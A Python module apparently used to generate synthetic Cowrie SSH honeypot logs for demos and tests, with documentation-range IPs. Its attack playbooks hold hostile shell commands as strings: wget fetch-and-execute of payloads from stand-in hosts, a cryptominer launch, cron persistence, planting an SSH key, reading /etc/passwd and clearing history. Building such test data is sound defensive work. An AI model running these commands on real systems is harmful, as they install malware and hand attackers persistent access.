"""Deterministic SYNTHETIC Cowrie events for demos and tests. IPs are RFC 5737 documentation ranges and ASNs are RFC 5398
documentation numbers, so no real host is ever portrayed as an attacker."""
from __future__ import annotations

import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

POOL = [("203.0.113", 64496, "DEMO-NET-A (synthetic)", "US", "SSH-2.0-libssh2_1.10.0", "ec7378c1a82f5a8fc7c8b7a3"),
        ("198.51.100", 64497, "DEMO-NET-B (synthetic)", "NL", "SSH-2.0-Go", "92f1e2c5a18b9a0e12d3f4a1"),
        ("192.0.2", 64498, "DEMO-NET-C (synthetic)", "SG", "SSH-2.0-paramiko_3.4", "4a22b1e98f0c11d4a7c8e901")]
CAMPAIGNS = [
    ["uname -a; lscpu; free -m", "ps aux | grep -E 'xmrig|kdevtmpfsi'; pkill -9 xmrig", "wget http://198.51.100.{n}:8080/kdevtmpfsi -O /tmp/kdevtmpfsi; chmod +x /tmp/kdevtmpfsi",
     "/tmp/kdevtmpfsi --donate-level 1 -o stratum+tcp://pool.example:3333 -u WALLET{n}", "crontab -l; echo '*/15 * * * * /tmp/kdevtmpfsi' | crontab -; history -c"],
    ["id; whoami; w", "mkdir -p ~/.ssh && echo 'ssh-rsa AAAAB3NzaC1yc2E{n}x root@bot' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys",
     "cat /etc/passwd; ip a", "passwd root; unset HISTFILE; history -c"],
    ["cd /tmp || cd /var/run; busybox wget http://203.0.113.{n}/bins/x86 -O /tmp/x{n}; chmod 777 /tmp/x{n}; /tmp/x{n}", "rm -rf /tmp/x{n} ~/.bash_history; history -c"],
]
CREDS = [("root", "123456"), ("root", "admin"), ("admin", "admin"), ("ubuntu", "ubuntu"), ("postgres", "postgres"), ("root", "Winter2026!Corp")]


def generate_demo_logs(out_file, n_sessions: int = 300, seed: int = 7, end: datetime | None = None) -> int:
    rng = random.Random(seed)
    end = end or datetime.now(timezone.utc)
    ev = []
    for i in range(n_sessions):
        sid = f"demo{i:05x}"
        pre, asn, org, cc, ver, hassh = rng.choice(POOL)
        ip, t = f"{pre}.{rng.randint(1, 254)}", end - timedelta(minutes=rng.randint(1, 7 * 24 * 60))

        def add(eid, dt, sid=sid, t=t, ip=ip, **kw):  # bind loop variables explicitly
            ev.append({"eventid": eid, "session": sid, "timestamp": (t + timedelta(seconds=dt)).isoformat(), "src_ip": ip, "synthetic": True, **kw})
        add("cowrie.session.connect", 0, src_port=rng.randint(32000, 65000), dst_port=2222, protocol="ssh", asn=asn, as_org=org, country_code=cc)
        add("cowrie.client.version", 1, version=ver)
        add("cowrie.client.kex", 1.5, hassh=hassh)
        dt = 2.0
        for _ in range(rng.randint(1, 5)):
            u, p = rng.choice(CREDS)
            add("cowrie.login.failed", dt, username=u, password=p)
            dt += 1.5
        if rng.random() < 0.6:
            u, p = rng.choice(CREDS[:4])
            pb = rng.randrange(len(CAMPAIGNS) + 1)  # ground truth for self-tests; real Cowrie logs have no such field
            add("cowrie.login.success", dt, username=u, password=p, playbook=pb if pb < len(CAMPAIGNS) else None)
            if rng.random() < 0.15:
                add("cowrie.direct-tcpip.request", dt + 0.2, dst_ip=f"198.51.100.{rng.randint(1, 254)}", dst_port=rng.choice([25, 80, 443, 3306]))
            for cmd in (CAMPAIGNS[pb] if pb < len(CAMPAIGNS) else []):
                dt += rng.uniform(1, 4)
                cmd = cmd.format(n=rng.randint(2, 250))
                add("cowrie.command.input", dt, input=cmd)
                if "wget http" in cmd:
                    url = next(tok for tok in cmd.split() if tok.startswith("http"))
                    add("cowrie.session.file_download", dt + 0.5, url=url, shasum=f"{rng.getrandbits(256):064x}", size=rng.choice([48290, 1420980]))
        add("cowrie.session.closed", dt + 1, duration=round(dt + 1, 2))
    out = Path(out_file)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text("".join(json.dumps(e) + "\n" for e in sorted(ev, key=lambda e: e["timestamp"])), encoding="utf-8")
    return len(ev)
